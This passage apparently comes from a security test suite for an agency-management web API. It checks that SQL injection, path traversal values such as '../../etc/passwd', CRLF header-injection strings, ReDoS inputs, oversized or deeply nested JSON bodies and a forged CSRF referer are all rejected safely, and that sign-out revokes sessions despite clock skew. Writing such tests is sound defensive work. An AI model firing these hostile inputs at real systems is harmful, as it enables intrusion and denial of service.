      const got = await call(agencyGet, `/api/agencies/${agencyId}`, {
        cookie: cookie(u),
        params: { agencyId },
      });
      expect((got.json as { agency: { name: string; slug: string } }).agency.name).toBe(name);
      expect((got.json as { agency: { slug: string } }).agency.slug).toMatch(/^[a-z0-9-]+$/);
    }
    // Five agencies, five new owner memberships, and every table still there.
    expect((await owner('select 1 from memberships')).rowCount).toBe((members ?? 0) + 5);
    expect((await owner('select 1 from agencies where id = $1', [a.agencyId])).rowCount).toBe(1);
  });

  it('SQL in ids, slugs, emails, roles and tokens is a 4xx with a fixed body, never a 500', async () => {
    const start = Date.now();
    for (const p of SQLI) {
      const results = await Promise.all([
        call(agencyGet, `/api/agencies/${encodeURIComponent(p)}`, {
          cookie: cookie(a.owner),
          params: { agencyId: p },
        }),
        call(inviteDelete, `/api/agencies/${a.agencyId}/invites/x`, {
          method: 'DELETE',
          cookie: cookie(a.owner),
          params: { agencyId: a.agencyId, inviteId: p },
        }),
        call(memberDelete, `/api/agencies/${a.agencyId}/members/x`, {
          method: 'DELETE',
          cookie: cookie(a.owner),
          params: { agencyId: a.agencyId, userId: p },
        }),
        call(memberPatch, `/api/agencies/${a.agencyId}/members/x`, {
          method: 'PATCH',
          cookie: cookie(a.owner),
          params: { agencyId: a.agencyId, userId: `${a.agent.userId}${p}` },
          body: { role: 'admin' },
        }),
        call(invitesPost, `/api/agencies/${a.agencyId}/invites`, {
          method: 'POST',
          cookie: cookie(a.owner),
          params: { agencyId: a.agencyId },
          body: { email: `sqli @b.co${p}`, role: 'agent' },
        }),
        call(invitesPost, `/api/agencies/${a.agencyId}/invites`, {
          method: 'POST',
          cookie: cookie(a.owner),
          params: { agencyId: a.agencyId },
          body: { email: 'sqli.role@example.com', role: p },
        }),
        call(agenciesPost, '/api/agencies', {
          method: 'POST',
          cookie: cookie(a.owner),
          body: { name: 'Slug Injection', slug: p },
        }),
        accept(a.agent.userId, p),
      ]);
      for (const res of results) {
        expect(res.status, `${p} -> ${res.text}`).toBeGreaterThanOrEqual(400);
        expect(res.status, `${p} -> ${res.text}`).toBeLessThan(500);
        expect(Object.keys(res.json as object)).toEqual(['error']);
        expect(res.text).not.toMatch(/syntax error|pg_|SELECT|relation|column|at .*\.(ts|js):\d+/i);
        expect(res.text).not.toContain(p);
      }
    }
    // No payload made the database sleep.
    expect(Date.now() - start).toBeLessThan(4500);
    expect(await membership(a.agencyId, a.agent.userId)).toBe('agent/active');
    expect((await owner("select 1 from agencies where name = 'Slug Injection'")).rowCount).toBe(0);
  });

  it.each([
    '..',
    '../../etc/passwd',
    '..%2f..%2fapi%2fme',
    '%2e%2e%2f',
    `${'0'.repeat(8)}-0000-4000-8000-${'0'.repeat(12)}/../../me`,
    '....//....//',
    'C:\\Windows\\win.ini',
    '/etc/passwd',
    'file:///etc/passwd',
    '.',
    '',
  ])('path traversal in a route parameter (%j) is a 400 on every dynamic route', async (p) => {
    const session = cookie(a.owner);
    const results = [
      await call(agencyGet, '/api/agencies/x', { cookie: session, params: { agencyId: p } }),
      await call(invitesGet, '/api/agencies/x/invites', {
        cookie: session,
        params: { agencyId: p },
      }),
      await call(inviteDelete, '/api/agencies/x/invites/y', {
        method: 'DELETE',
        cookie: session,
        params: { agencyId: a.agencyId, inviteId: p },
      }),
      await call(memberDelete, '/api/agencies/x/members/y', {
        method: 'DELETE',
        cookie: session,
        params: { agencyId: a.agencyId, userId: p },
      }),
    ];
    for (const res of results) {
      expect([res.status, errorOf(res).code]).toEqual([400, 'invalid_input']);
    }
  });

  it('CR and LF in a stored name never reach a response header or split a log line', async () => {
    const u = await makeUser(h.db, 'sec-crlf');
    const start = h.logs.length;
    const name = 'Line One\r\nX-Injected: yes\r\n\r\n{"level":"error","msg":"forged"}';
    const created = await call(agenciesPost, '/api/agencies', {
      method: 'POST',
      cookie: cookie(u),
      body: { name },
    });
    expect(created.status).toBe(201);
    expect(created.headers.get('x-injected')).toBeNull();
    for (const [, value] of created.headers.entries()) expect(value).not.toMatch(/[\r\n]/);
    const lines = h.logs.slice(start);
    expect(lines.length).toBeGreaterThan(0);
    expect(lines.some((l) => l.msg === 'forged')).toBe(false);
    expect(JSON.stringify(lines)).not.toContain('X-Injected');
  });
});

describe('3.5 and 3.13 hostile bodies and expensive inputs', () => {
  const post = (
    rawBody: string,
    headers: Record<string, string> = {},
    contentType = 'application/json',
  ): Promise<CallResult> =>
    call(agenciesPost, '/api/agencies', {
      method: 'POST',
      cookie: cookie(a.owner),
      rawBody,
      headers,
      contentType,
    });

  it('deeply nested JSON, huge numbers and odd top-level values are a 400 without crashing', async () => {
    for (const rawBody of [
      `${'['.repeat(7000)}${']'.repeat(7000)}`,
      `${'{"a":'.repeat(2500)}1${'}'.repeat(2500)}`,
      `{"name":${'['.repeat(5000)}"x"${']'.repeat(5000)}}`,
      '{"name":1e999}',
      '{"name":-0}',
      'null',
      'true',
      '"name"',
      '123',
      '',
      ' ',
      '{"name":"x"}{"name":"y"}',
      '{"name":"x",}',
      "{'name':'x'}",
    ]) {
      const res = await post(rawBody);
      expect([res.status, errorOf(res).code], rawBody.slice(0, 30)).toEqual([400, 'invalid_input']);
    }
  });

  it('a body over 16 KiB is a 413 whether Content-Length is absent, honest or a lie', async () => {
    const big = JSON.stringify({ name: 'x', pad: 'y'.repeat(17_000) });
    for (const headers of [
      {},
      { 'Content-Length': String(big.length) },
      { 'Content-Length': '10' },
    ]) {
      const res = await post(big, headers);
      expect([res.status, errorOf(res).code]).toEqual([413, 'payload_too_large']);
    }
    // Multi-byte characters are counted in bytes, not UTF-16 units.
    const wide = JSON.stringify({ name: '€'.repeat(6000) });
    expect(wide.length).toBeLessThan(16 * 1024);
    expect((await post(wide)).status).toBe(413);
  });

  it('ReDoS: worst-case inputs for every pattern applied to user input finish quickly', async () => {
    const timed = async (fn: () => unknown): Promise<number> => {
      const t0 = performance.now();
      await fn();
      return performance.now() - t0;
    };
    // The slug generator (replace patterns) on the longest name the schema lets through.
    for (const name of [
      '-'.repeat(400),
      'a-'.repeat(200),
      `${'\u0301'.repeat(399)}a`,
      ' '.repeat(400),
    ]) {
      expect(await timed(() => generateSlug(name))).toBeLessThan(200);
    }
    // The log redactor scans error messages, which can carry input.
    for (const text of [
      '1'.repeat(200_000),
      '+1 '.repeat(60_000),
      '(1'.repeat(80_000),
      '2026-01-01T'.repeat(20_000),
      '%2B1-'.repeat(40_000),
    ]) {
      expect(await timed(() => redactPhones(text)), text.slice(0, 12)).toBeLessThan(2000);
    }
    // The email pattern lives in the database; the longest address the schema lets through.
    // (All are refused: too long, or not an address. An admin sends them, so the database is reached.)
    for (const email of [
      `${'a'.repeat(150)}@${'.'.repeat(160)}`,
      `${'a.'.repeat(120)}@${'b.'.repeat(38)}`,
      `a@${'b.'.repeat(159)}`,
      `${'@'.repeat(320)}`,
      `a@b${' '.repeat(300)}.co`,
      `${'a.'.repeat(126)}@`,
      `${'a.'.repeat(127)}`,
      `a@${'.'.repeat(250)} `.padEnd(254, '@'),
    ]) {
      const ms = await timed(async () => {
        const res = await call(invitesPost, `/api/agencies/${a.agencyId}/invites`, {
          method: 'POST',
          cookie: cookie(a.admin),
          params: { agencyId: a.agencyId },
          body: { email, role: 'agent' },
        });
        expect([res.status, errorOf(res).code], email.slice(0, 12)).toEqual([400, 'invalid_email']);
      });
      expect(ms, email.slice(0, 12)).toBeLessThan(2000);
    }
    // The content-type pattern.
    const type = `application/json${' '.repeat(50_000)}x`;
    const t0 = performance.now();
    expect((await post('{"name":"x"}', {}, type)).status).toBe(415);
    expect(performance.now() - t0).toBeLessThan(500);
  });
});

describe('3.3 sign-out', () => {
  it('cannot be triggered by a GET-style request without Origin, and revokes only the caller', async () => {
    const one = await h.signIn({
      sub: 'sec-out-1',
      email: 'out.one@example.com',
      emailVerified: true,
    });
    const two = await h.signIn({
      sub: 'sec-out-2',
      email: 'out.two@example.com',
      emailVerified: true,
    });
    const forged = await call(logoutPost, '/api/auth/logout', {
      method: 'POST',
      cookie: one.cookie,
      origin: null,
      referer: 'https://evil.example/logout-csrf.html',
    });
    expect(forged.status).toBe(403);
    expect((await me(one.cookie)).status).toBe(200);

    // Signing out with someone else's user id in the body, the query or a header ends only one's own session.
    const out = await call(logoutPost, '/api/auth/logout?userId=x', {
      method: 'POST',
      cookie: one.cookie,
      headers: { 'X-User-Id': 'sec-out-2' },
    });
    expect(out.status).toBe(303);
    expect(out.headers.get('location')).toBe('/');
    expect((await me(one.cookie)).status).toBe(401);
    expect((await me(two.cookie)).status).toBe(200);
  });

  // SEC-03: the sign-out cut-off is at least the database clock and at least the issue time of the cookie being
  // ended, capped at 10 minutes ahead of the database clock. A validly sealed cookie issued shortly ahead of the
  // database clock (a web clock ahead, the database clock stepped back, a legacy cookie) is dead after sign-out.
  it('SEC-03: sign-out revokes the session even when the web clock is ahead of the database clock', async () => {
    const user = await makeUser(h.db, 'sec-skew');
    const skewed = h.cookieFor(user.userId, new Date(Date.now() + 5_000));
    expect((await me(skewed)).status).toBe(200);
    const out = await call(logoutPost, '/api/auth/logout', { method: 'POST', cookie: skewed });
    expect(out.status).toBe(303);
    // The copy of the cookie held by another device (or an attacker) must be dead now.
    expect((await me(skewed)).status).toBe(401);
  });

  describe('SEC-03: a cookie issued minutes ahead of the database clock', () => {
    const IDENTITY = { sub: 'sec03-ahead', email: 'sec03.ahead@example.com', emailVerified: true };
    const userIdOf = (cookie: string): string => {
      const value = cookie
        .split('; ')
        .find((c) => c.startsWith(h.names.session))
        ?.split('=')[1];
      const session = readSession(value, [h.sessionSecret], new Date(), 600);
      expect(session).not.toBeNull();
      return (session as { userId: string }).userId;
    };
    const signOut = (cookie: string): Promise<CallResult> =>
      call(logoutPost, '/api/auth/logout', { method: 'POST', cookie });

    it('dies on sign-out; an immediate sign-in works and survives; a second cycle works too', async () => {
      const first = await h.signIn(IDENTITY);
      const userId = userIdOf(first.cookie);
      const ahead = h.cookieFor(userId, new Date(Date.now() + 5 * 60_000));
      expect((await me(ahead)).status).toBe(200);
      expect((await signOut(ahead)).status).toBe(303);
      expect((await me(ahead)).status).toBe(401);
      expect((await me(first.cookie)).status).toBe(401);

      // Right after: the new session is issued past the cut-off (which is ~5 minutes ahead of the database).
      const second = await h.signIn(IDENTITY);
      expect((await me(second.cookie)).status).toBe(200);
      expect((await me(second.cookie)).status).toBe(200);

      // Second cycle.
      expect((await signOut(second.cookie)).status).toBe(303);
      expect((await me(second.cookie)).status).toBe(401);
      const third = await h.signIn(IDENTITY);
      expect((await me(third.cookie)).status).toBe(200);
      expect((await me(second.cookie)).status).toBe(401);
    });

    it('a hostile far-future presented time cannot push the cut-off more than 10 minutes ahead', async () => {
      const first = await h.signIn({ ...IDENTITY, sub: 'sec03-hostile' });
      const userId = userIdOf(first.cookie);
      const before = await h.db.system.databaseTimeMs();
      for (const hostile of [
        Date.now() + 86_400_000,
        1e300,
        Number.POSITIVE_INFINITY,
        Number.NaN,
      ]) {
        await h.db.system.revokeSessions(userId, hostile);
      }
      const after = await h.db.system.databaseTimeMs();
      const cutoff = (await h.db.system.getUser(userId))?.sessionsValidAfterMs as number;
      expect(cutoff).toBeGreaterThanOrEqual(before - 1);
      expect(cutoff).toBeLessThanOrEqual(after + 10 * 60_000);
      const next = await h.signIn({ ...IDENTITY, sub: 'sec03-hostile' });
      expect((await me(next.cookie)).status).toBe(200);
    });
  });
});
